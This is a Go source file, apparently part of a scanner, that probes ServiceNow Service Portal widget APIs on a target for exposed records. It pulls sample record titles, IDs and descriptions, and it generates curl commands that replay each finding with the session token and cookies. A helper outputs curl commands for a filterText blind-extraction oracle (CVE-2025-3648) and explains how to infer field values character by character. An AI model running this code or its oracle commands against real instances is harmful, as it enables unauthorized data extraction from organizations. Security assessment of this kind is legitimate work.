package main

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"sort"
	"strings"
)

// WidgetStatus represents the outcome of probing a widget.
type WidgetStatus string

const (
	StatusExposed       WidgetStatus = "exposed"
	StatusNotExposed    WidgetStatus = "not_exposed"
	StatusCountOracle   WidgetStatus = "count_oracle"
	StatusWidgetMissing WidgetStatus = "widget_not_found"
	StatusTokenError    WidgetStatus = "token_error"
	StatusError         WidgetStatus = "error"
)

var errWidgetNotFound = errors.New("widget_not_found")

// RecordSample is a concise record returned by an exposed widget.
type RecordSample struct {
	Title   string `json:"title"`
	ID      string `json:"id"`
	Link    string `json:"link"`
	Snippet string `json:"snippet"`
}

// WidgetResult holds the result of probing a single widget on a target.
type WidgetResult struct {
	ID             string         `json:"id"`
	Name           string         `json:"name"`
	Status         WidgetStatus   `json:"status"`
	RecordCount    int            `json:"record_count"`
	SampleCount    int            `json:"sample_count,omitempty"`
	EvidenceFields []string       `json:"evidence_fields,omitempty"`
	Samples        []RecordSample `json:"samples,omitempty"`
	Hints          []Hint         `json:"hints,omitempty"`
	Reproduction   *Reproduction  `json:"reproduction,omitempty"`
	Error          string         `json:"error,omitempty"`
}

// Reproduction contains the request material needed to replay an exposed finding.
type Reproduction struct {
	Method     string            `json:"method"`
	URL        string            `json:"url"`
	Headers    map[string]string `json:"headers"`
	Body       string            `json:"body"`
	StatusCode int               `json:"status_code"`
	Curl       string            `json:"curl"`
	OracleHint string            `json:"oracle_hint,omitempty"`
}

// widgetResponse models the JSON returned by the widget API.
type widgetResponse struct {
	Result struct {
		InvalidToken bool `json:"invalid_token"`
		Data         struct {
			Results struct {
				Meta struct {
					Count           int  `json:"count"`
					ReturnedResults int  `json:"returned_results"`
					HasMore         bool `json:"has_more_results"`
				} `json:"meta"`
				Results []map[string]any `json:"results"`
			} `json:"results"`
		} `json:"data"`
	} `json:"result"`
}

// ProbeWidget checks whether a widget is accessible and returns data.
func ProbeWidget(ctx context.Context, session *Session, widget Widget, client *http.Client) *WidgetResult {
	result := &WidgetResult{ID: widget.ID, Name: widget.Name}

	wr, statusCode, err := queryWidget(ctx, session, widget.ID, 1, client)
	if err != nil {
		if errors.Is(err, errWidgetNotFound) {
			result.Status = StatusWidgetMissing
			return result
		}
		result.Status = StatusError
		result.Error = err.Error()
		return result
	}

	if wr.Result.InvalidToken {
		result.Status = StatusTokenError
		result.Error = "invalid_token response"
		return result
	}

	count := wr.Result.Data.Results.Meta.Count
	evidenceFields := evidenceFields(wr.Result.Data.Results.Results)
	if count > 0 && len(evidenceFields) > 0 {
		result.Status = StatusExposed
		result.RecordCount = count
		result.EvidenceFields = evidenceFields
		result.Reproduction = BuildReproduction(session, widget.ID, 1, statusCode)
	} else if count > 0 {
		result.Status = StatusCountOracle
		result.RecordCount = count
		result.Error = "count without evidence — blind extraction may be possible"
		repro := BuildReproduction(session, widget.ID, 1, statusCode)
		if repro != nil {
			repro.OracleHint = BuildOracleHint(session, widget.ID)
		}
		result.Reproduction = repro
	} else if count == 0 && len(wr.Result.Data.Results.Results) == 0 {
		// Widget responded but no data — could be not exposed or empty.
		// Check if we got a structured response at all.
		result.Status = StatusNotExposed
	} else {
		result.Status = StatusNotExposed
	}

	return result
}

// CollectSamples fetches sample records from an exposed widget.
func CollectSamples(ctx context.Context, session *Session, widgetID string, count int, client *http.Client) ([]RecordSample, error) {
	wr, _, err := queryWidget(ctx, session, widgetID, count, client)
	if err != nil {
		return nil, err
	}
	if wr.Result.InvalidToken {
		return nil, fmt.Errorf("invalid_token on sample collection")
	}

	var records []RecordSample
	for _, r := range wr.Result.Data.Results.Results {
		records = append(records, RecordSample{
			Title:   stringField(r, "title"),
			ID:      firstStringField(r, "id", "sys_id", "number"),
			Link:    resolveLink(session.Target, firstStringField(r, "link", "url")),
			Snippet: firstStringField(r, "snippet", "text", "short_description", "description"),
		})
	}
	return records, nil
}

func queryWidget(ctx context.Context, session *Session, widgetID string, end int, client *http.Client) (*widgetResponse, int, error) {
	req, _, err := buildWidgetRequest(ctx, session, widgetID, end)
	if err != nil {
		return nil, 0, err
	}

	resp, err := client.Do(req)
	if err != nil {
		return nil, 0, fmt.Errorf("widget request: %w", err)
	}
	defer resp.Body.Close()

	if resp.StatusCode == 404 {
		return nil, resp.StatusCode, errWidgetNotFound
	}
	if resp.StatusCode != 200 && resp.StatusCode != 201 {
		return nil, resp.StatusCode, fmt.Errorf("HTTP %d", resp.StatusCode)
	}

	body, err := io.ReadAll(io.LimitReader(resp.Body, 4<<20))
	if err != nil {
		return nil, resp.StatusCode, fmt.Errorf("reading body: %w", err)
	}

	var wr widgetResponse
	if err := json.Unmarshal(body, &wr); err != nil {
		return nil, resp.StatusCode, fmt.Errorf("parsing JSON: %w (first 200 bytes: %s)", err, truncate(string(body), 200))
	}

	return &wr, resp.StatusCode, nil
}

func buildWidgetRequest(ctx context.Context, session *Session, widgetID string, end int) (*http.Request, string, error) {
	url := fmt.Sprintf("https://%s/api/now/sp/widget/%s", session.Target, widgetID)

	payload := fmt.Sprintf(`{"payload":{"start":0,"end":%d}}`, end)
	req, err := http.NewRequestWithContext(ctx, "POST", url, bytes.NewBufferString(payload))
	if err != nil {
		return nil, "", fmt.Errorf("creating request: %w", err)
	}

	setHeaders(req)
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("Accept", "application/json")
	req.Header.Set("X-UserToken", session.Token)

	for _, c := range session.Cookies {
		req.AddCookie(c)
	}

	return req, payload, nil
}

func BuildReproduction(session *Session, widgetID string, end, statusCode int) *Reproduction {
	req, payload, err := buildWidgetRequest(context.Background(), session, widgetID, end)
	if err != nil {
		return nil
	}

	headers := reproductionHeaders(req, session.Cookies)

	return &Reproduction{
		Method:     req.Method,
		URL:        req.URL.String(),
		Headers:    headers,
		Body:       payload,
		StatusCode: statusCode,
		Curl:       curlCommand(req.Method, req.URL.String(), headers, payload),
	}
}

// cookieHeader renders cookies the way the scan requests send them. Session
// cookies come from Set-Cookie, so their attributes (Path, Expires, HttpOnly)
// must not leak into the reproduction's Cookie header.
func cookieHeader(cookies []*http.Cookie) string {
	parts := make([]string, 0, len(cookies))
	for _, c := range cookies {
		parts = append(parts, (&http.Cookie{Name: c.Name, Value: c.Value}).String())
	}
	return strings.Join(parts, "; ")
}

func reproductionHeaders(req *http.Request, cookies []*http.Cookie) map[string]string {
	headers := map[string]string{
		"User-Agent":   req.Header.Get("User-Agent"),
		"Accept":       req.Header.Get("Accept"),
		"Content-Type": req.Header.Get("Content-Type"),
		"X-UserToken":  req.Header.Get("X-UserToken"),
	}
	if cookie := cookieHeader(cookies); cookie != "" {
		headers["Cookie"] = cookie
	}
	for k, v := range headers {
		if strings.TrimSpace(v) == "" {
			delete(headers, k)
		}
	}
	return headers
}

func curlCommand(method, requestURL string, headers map[string]string, body string) string {
	keys := make([]string, 0, len(headers))
	for k := range headers {
		keys = append(keys, k)
	}
	sort.Strings(keys)

	parts := []string{"curl", "-i", "-sS", "-X", shellQuote(method), shellQuote(requestURL)}
	for _, k := range keys {
		parts = append(parts, "-H", shellQuote(k+": "+headers[k]))
	}
	if body != "" {
		parts = append(parts, "--data", shellQuote(body))
	}
	return strings.Join(parts, " ")
}

func shellQuote(s string) string {
	return "'" + strings.ReplaceAll(s, "'", "'\\''") + "'"
}

func stringField(record map[string]any, key string) string {
	if v, ok := record[key]; ok {
		if s, ok := v.(string); ok {
			return s
		}
	}
	return ""
}

func firstStringField(record map[string]any, keys ...string) string {
	for _, key := range keys {
		if value := stringField(record, key); value != "" {
			return value
		}
	}
	return ""
}

func evidenceFields(results []map[string]any) []string {
	fields := map[string]struct{}{}
	for _, result := range results {
		collectEvidenceFields("", result, fields)
	}

	out := make([]string, 0, len(fields))
	for field := range fields {
		out = append(out, field)
	}
	sort.Strings(out)
	return out
}

func collectEvidenceFields(prefix string, value any, fields map[string]struct{}) {
	switch v := value.(type) {
	case map[string]any:
		for key, child := range v {
			name := key
			if prefix != "" {
				name = prefix + "." + key
			}
			collectEvidenceFields(name, child, fields)
		}
	case []any:
		for _, child := range v {
			collectEvidenceFields(prefix, child, fields)
		}
	case string:
		if strings.TrimSpace(v) != "" && evidenceFieldName(prefix) {
			fields[prefix] = struct{}{}
		}
	case float64, bool:
		if evidenceFieldName(prefix) {
			fields[prefix] = struct{}{}
		}
	}
}

func evidenceFieldName(name string) bool {
	if name == "" {
		return false
	}
	if strings.HasSuffix(name, "display_value") {
		return true
	}
	switch name {
	case "title", "id", "sys_id", "number", "link", "url", "snippet", "text", "short_description", "description":
		return true
	default:
		return false
	}
}

// BuildOracleHint returns a curl command demonstrating the filterText blind extraction technique.
func BuildOracleHint(session *Session, widgetID string) string {
	url := fmt.Sprintf("https://%s/api/now/sp/widget/%s", session.Target, widgetID)
	headers := map[string]string{
		"Content-Type": "application/json",
		"Accept":       "application/json",
		"X-UserToken":  session.Token,
	}
	if cookie := cookieHeader(session.Cookies); cookie != "" {
		headers["Cookie"] = cookie
	}
	// The record count responds to filterText, which enables blind inference
	// (CVE-2025-3648). A common prefix returns a non-zero count; an unlikely
	// string returns 0. The delta between the two proves the data is queryable
	// without any record ever being returned. Extend the matching prefix one
	// character at a time to infer field values.
	match := curlCommand("POST", url, headers, `{"filterText":"a","payload":{"start":0,"end":1}}`)
	noMatch := curlCommand("POST", url, headers, `{"filterText":"zqxj9","payload":{"start":0,"end":1}}`)
	return "# common prefix -> result.data.count > 0:\n" + match +
		"\n# unlikely string -> result.data.count == 0 (the delta confirms the oracle):\n" + noMatch
}

func resolveLink(target, link string) string {
	link = strings.TrimSpace(link)
	if link == "" {
		return ""
	}

	parsed, err := url.Parse(link)
	if err != nil {
		return link
	}
	if parsed.IsAbs() {
		if parsed.Scheme == "http" || parsed.Scheme == "https" {
			return parsed.String()
		}
		return link
	}
	if parsed.Host != "" {
		parsed.Scheme = "https"
		return parsed.String()
	}

	u := url.URL{Scheme: "https", Host: target}
	u.Path = parsed.Path
	u.RawQuery = parsed.RawQuery
	u.Fragment = parsed.Fragment

	if strings.HasPrefix(link, "?") {
		u.Path = "/sp"
	} else if u.Path != "" && !strings.HasPrefix(u.Path, "/") {
		u.Path = "/" + u.Path
	}
	return u.String()
}

func truncate(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n] + "..."
}
